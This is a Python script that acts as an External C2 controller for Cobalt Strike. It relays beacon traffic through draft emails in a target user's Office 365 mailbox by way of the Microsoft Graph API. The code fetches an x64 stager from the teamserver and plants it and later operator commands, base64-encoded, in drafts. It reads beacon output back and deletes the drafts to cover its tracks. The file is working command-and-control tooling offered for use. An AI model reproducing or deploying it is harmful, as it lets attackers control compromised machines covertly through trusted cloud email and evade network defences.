#!/usr/bin/env python3
import socket
import sys
import os
from time import sleep
import struct
import requests
import base64
import json
import time

# ===== O365 CONFIGURATION =====
# You must register an app in Azure AD to get these
TENANT_ID = "YOUR_TENANT_ID"
CLIENT_ID = "YOUR_CLIENT_ID"
CLIENT_SECRET = "YOUR_CLIENT_SECRET" 
# Scope must include: Mail.ReadWrite
USER_ID = "target_user@domain.com" # The user whose drafts we are using
GRAPH_API_BASE = "https://graph.microsoft.com/v1.0"
# ===== END CONFIG =====

# Global token cache
access_token = None
token_expires_at = 0

def get_access_token():
    global access_token, token_expires_at
    
    # Return cached token if still valid (with 5 min buffer)
    if access_token and time.time() < (token_expires_at - 300):
        return access_token
        
    print("[*] Refreshing O365 Access Token...")
    url = f"https://login.microsoftonline.com/{TENANT_ID}/oauth2/v2.0/token"
    data = {
        "client_id": CLIENT_ID,
        "scope": "https://graph.microsoft.com/.default",
        "client_secret": CLIENT_SECRET,
        "grant_type": "client_credentials"
    }
    
    try:
        response = requests.post(url, data=data, timeout=10)
        if response.status_code == 200:
            js = response.json()
            access_token = js['access_token']
            token_expires_at = time.time() + js['expires_in']
            print(f"[+] Got new access token (expires in {js['expires_in']}s)")
            return access_token
        else:
            print(f"[-] Failed to get token: {response.text}")
            return None
    except Exception as e:
        print(f"[-] Token request error: {e}")
        return None

def createSocket():
    d = {}
    if len(sys.argv) >= 3:
        cs_ip = sys.argv[1]
        cs_port = int(sys.argv[2])
    else:
        cs_ip = '127.0.0.1'
        cs_port = 2222
    
    print("Connecting to CS at %s:%d" % (cs_ip, cs_port))
    d['sock'] = socket.create_connection((cs_ip, cs_port))
    d['state'] = 1
    return (d)

def recv_frame(sock):
    try:
        chunk = sock.recv(4)
    except:
        return b""
    if len(chunk) < 4:
        return b""
    slen = struct.unpack('<I', chunk)[0]
    chunk = sock.recv(slen)
    while len(chunk) < slen:
        chunk = chunk + sock.recv(slen - len(chunk))
    return chunk

def send_frame(sock, chunk):
    slen = struct.pack('<I', len(chunk))
    sock.sendall( slen + chunk )

def getStage(sock):
    send_frame(sock, b"arch=x64")
    send_frame(sock, b"pipename=srvsvc-1-5-5-04843")
    send_frame(sock, b"block=100")
    send_frame(sock, b"go")
    stager = recv_frame(sock)
    return stager

# ===== O365 API FUNCTIONS =====

def o365_read_beacon(session_name):
    """Read beacon output from Drafts"""
    token = get_access_token()
    if not token: return None, None
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    # Search for drafts with specific subject (session_name + suffix)
    # Filter for session_name.bea
    subject_filter = f"{session_name}.bea"
    url = f"{GRAPH_API_BASE}/users/{USER_ID}/messages?$filter=isDraft eq true and subject eq '{subject_filter}'&$select=id,body,subject"
    
    try:
        response = requests.get(url, headers=headers, timeout=10)
        if response.status_code == 200:
            result = response.json()
            if 'value' in result and len(result['value']) > 0:
                # Found a message
                msg = result['value'][0]
                msg_id = msg['id']
                
                # Content is in body (likely HTML wrapped, key is to put base64 in a specific tag or just raw text depending on impl)
                # For simplicity, let's assume body content is just the base64 string
                # API returns body as object: {"contentType": "html", "content": "..."}
                content_html = msg.get('body', {}).get('content', '')
                
                # Cleanup HTML tags if present (simple strip)
                # Or usually we just put the base64 string directly
                # If beacon writes plaintext body, we might get extra HTML wrapper
                # We'll assume the beacon writes pure text body for now or easily parseable
                
                # Let's clean it up roughly
                import re
                clean_content = re.sub('<[^<]+?>', '', content_html).strip()
                clean_content = clean_content.replace('&nbsp;', '')
                
                try:
                    data = base64.b64decode(clean_content)
                    print(f"Read {len(data)} bytes from O365 draft {subject_filter}")
                    return data, msg_id
                except:
                    print(f"[-] Failed to decode base64 from draft {subject_filter}")
                    return None, msg_id # Return ID so we can maybe delete it if it's garbage?
            else:
                return None, None
        else:
            print(f"[-] O365 read failed: {response.text}")
            return None, None
    except Exception as e:
        print(f"[-] O365 read error: {e}")
        return None, None

def o365_write_task(session_name, data):
    """Write C2 task to O365 Draft"""
    # First, delete any old tasks to avoid race conditions/stale data
    # (Same fix as we applied to GitHub)
    o365_clean_file(session_name, True)
    
    token = get_access_token()
    if not token: return False
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    encoded_data = base64.b64encode(data).decode('utf-8')
    subject = f"{session_name}.beb"
    
    # Create draft
    url = f"{GRAPH_API_BASE}/users/{USER_ID}/messages"
    payload = {
        "subject": subject,
        "importance": "Normal",
        "isDraft": True,
        "body": {
            "contentType": "Text",
            "content": encoded_data
        }
    }
    
    try:
        response = requests.post(url, headers=headers, data=json.dumps(payload), timeout=10)
        if response.status_code in [200, 201]:
            print(f"Wrote {len(data)} bytes to O365 task {subject}")
            return True
        else:
            print(f"[-] O365 write failed: {response.text}")
            return False
    except Exception as e:
        print(f"[-] O365 write error: {e}")
        return False

def o365_clean_file(session_name, is_task=False):
    """Delete draft from O365"""
    token = get_access_token()
    if not token: return False
    
    suffix = ".beb" if is_task else ".bea"
    subject_filter = f"{session_name}{suffix}"
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    # Find ID first
    url = f"{GRAPH_API_BASE}/users/{USER_ID}/messages?$filter=isDraft eq true and subject eq '{subject_filter}'&$select=id"
    
    try:
        response = requests.get(url, headers=headers, timeout=10)
        if response.status_code == 200:
            result = response.json()
            if 'value' in result:
                for msg in result['value']:
                    msg_id = msg['id']
                    # Delete it
                    del_url = f"{GRAPH_API_BASE}/users/{USER_ID}/messages/{msg_id}"
                    requests.delete(del_url, headers=headers, timeout=5)
                    print(f"Deleted O365 draft {subject_filter}")
                return True
        return False
    except Exception as e:
        print(f"Clean error: {e}")
        return False

def check_o365_for_sessions():
    """List .bea drafts to find sessions"""
    token = get_access_token()
    if not token: return []
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    url = f"{GRAPH_API_BASE}/users/{USER_ID}/messages?$filter=isDraft eq true and contains(subject, '.bea')&$select=subject"
    
    try:
        response = requests.get(url, headers=headers, timeout=10)
        sessions = []
        if response.status_code == 200:
            result = response.json()
            if 'value' in result:
                for msg in result['value']:
                    subject = msg.get('subject', '')
                    if subject.endswith('.bea'):
                        sessions.append(subject) # Return full subject as "filename"
            return sessions
        return []
    except:
        return []

# ===== END O365 FUNCTIONS =====

beacons = {}

print("Starting O365 External C2 Controller...")
print("Please ensure credentials are set in the script.")
print("Waiting for beacon sessions...")

while(True):
  # Check O365 for new sessions
  o365_files = check_o365_for_sessions()
  
  if o365_files:
      print(f"[*] Detected {len(o365_files)} beacon file(s): {o365_files}")
  
  for o365_file in o365_files:
    session_name = o365_file[:-4]  # Remove .bea extension
    ffile = o365_file
    
    sys.stdout.flush()
    
    # Read data
    # Note: o365_read_beacon takes session_name and looks for .bea
    data, msg_id = o365_read_beacon(session_name)
    
    if ffile not in beacons:
      # New session
      if data and len(data) > 0:
        print("New beacon: %s" % session_name)
        beacons[ffile] = createSocket()
        
        ret = getStage(beacons[ffile]['sock'])
        if len(ret) > 0:
            print("got %s bytes stager" % len(ret))
            o365_write_task(session_name, ret)
        
        beacons[ffile]['state'] = 1
      else:
        pass
    else:
      # Existing session
      if data and len(data) > 0:
        sock = beacons[ffile]['sock']
        
        if (len(data) == 2 and data == b"go") or (len(data) == 3 and data[:2] == b"go"):
             # Skip GO markers
             continue

        print(f"📤 Beacon data: {len(data)} bytes")
        send_frame(sock, data)
        beacons[ffile]['last_data'] = data
        
        if beacons[ffile]['state'] == 1:
            beacons[ffile]['state'] = 2
            print(f"✅ Beacon registered in CS")
        
        # Clean up read message
        if msg_id:
            # We can use the generic cleaner or delete by ID. 
            # o365_clean_file uses subject.
            o365_clean_file(session_name, is_task=False)
            
        sleep(0.5)
        
        # Poll CS
        try:
            send_frame(sock, b"")
            sock.settimeout(2.0)
            ret = recv_frame(sock)
            sock.settimeout(None)
            if len(ret) > 1 and len(ret) < 100000:
                print(f"dt Command from CS: {len(ret)} bytes")
                o365_write_task(session_name, ret)
            elif len(ret) == 1:
                o365_write_task(session_name, ret)
        except socket.timeout:
            sock.settimeout(None)
        except Exception as e:
            print(f"Error polling CS: {e}")
            
      else:
        # No new data, keep alive
        if beacons[ffile]['state'] == 2:
             try:
                sock = beacons[ffile]['sock']
                # Keep alive logic same as before (every 3rd poll send data)
                if 'poll_count' not in beacons[ffile]: beacons[ffile]['poll_count'] = 0
                beacons[ffile]['poll_count'] += 1
                
                if beacons[ffile]['poll_count'] % 3 == 0 and 'last_data' in beacons[ffile]:
                    send_frame(sock, beacons[ffile]['last_data'])
                else:
                    send_frame(sock, b"")
                
                sock.settimeout(0.5)
                ret = recv_frame(sock)
                sock.settimeout(None)
                
                if len(ret) > 1 and len(ret) < 100000:
                    print(f"\n📥 COMMAND FROM CS: {len(ret)} bytes")
                    o365_write_task(session_name, ret)
                elif len(ret) == 1:
                    o365_write_task(session_name, ret)
             except socket.timeout:
                beacons[ffile]['sock'].settimeout(None)
             except:
                 pass
                 
  sleep(1)
